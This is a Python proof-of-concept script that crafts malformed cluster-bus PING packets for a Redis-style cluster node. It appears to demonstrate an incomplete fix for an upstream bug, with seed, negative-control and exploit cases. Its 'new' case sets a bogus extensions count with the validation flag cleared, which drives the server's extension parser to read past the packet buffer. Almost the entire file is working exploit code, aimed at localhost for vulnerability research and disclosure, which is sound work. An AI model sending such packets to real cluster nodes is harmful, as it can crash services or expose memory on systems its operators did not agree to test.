#!/usr/bin/env python3
"""Cluster-bus packet generator for the incomplete-fix PoC.

seed : gossip count overruns totlen (the upstream #16104 repro). EXT_DATA set.
new  : count=0, totlen=CLUSTERMSG_MIN_LEN, extensions=0xffff, EXT_DATA CLEAR.
       clusterProcessPacket() skips the extension validation loop because it is
       gated on FLAG0_EXT_DATA, then clusterProcessPingExtensions() walks
       hdr->extensions entries anyway -> reads past the packet.
neg1 : one well-formed unknown extension (len 8), EXT_DATA set.
neg2 : plain packet, no extensions at all.
"""
import socket, struct, sys, time

port   = int(sys.argv[1])
nodeid = sys.argv[2]
case   = sys.argv[3]
MINLEN = 2256

def build(case):
    count, totlen, ext, flag, exthdr = 0, MINLEN, 0, 0, None
    if case == "seed":
        count = 2 * MINLEN // 104 + 1        # 44
        totlen = MINLEN
        flag = 4; ext = 1                    # FLAG0_EXT_DATA + 1 extension
    elif case == "new":
        count, totlen, ext, flag = 0, MINLEN, 0xffff, 0
    elif case == "neg1":
        count, totlen, ext, flag = 0, MINLEN + 8, 1, 4
        exthdr = struct.pack(">II", 0xffff, 8)
    elif case == "neg2":
        count, totlen, ext, flag = 0, MINLEN, 0, 0
    else:
        raise SystemExit("bad case")

    pkt = bytearray(totlen)
    pkt[0:4] = b"RCmb"
    struct.pack_into(">I", pkt, 4, totlen)
    struct.pack_into(">H", pkt, 8, 1)
    struct.pack_into(">H", pkt, 10, port)
    struct.pack_into(">H", pkt, 12, 0)       # PING
    struct.pack_into(">H", pkt, 14, count)
    struct.pack_into(">Q", pkt, 16, 0)       # currentEpoch
    struct.pack_into(">Q", pkt, 24, 1)       # configEpoch
    struct.pack_into(">Q", pkt, 32, 0)       # offset
    pkt[40:80] = nodeid.encode().ljust(40, b"\0")[:40]
    pkt[2168:2168+10] = b"127.0.0.1\0"
    struct.pack_into(">H", pkt, 2214, ext)   # extensions
    struct.pack_into(">H", pkt, 2248, port)  # cport
    struct.pack_into(">H", pkt, 2250, 0)     # flags
    pkt[2252] = 1                            # state
    pkt[2253] = flag                         # mflags[0]
    if exthdr:
        pkt[MINLEN:MINLEN+8] = exthdr
    return bytes(pkt)

pkt = build(case)
s = socket.create_connection(("127.0.0.1", port + 10000), timeout=5)
s.sendall(pkt)
time.sleep(0.8)
print("case=%s bytes=%d count=%d" % (case, len(pkt), struct.unpack_from(">H", pkt, 14)[0]))
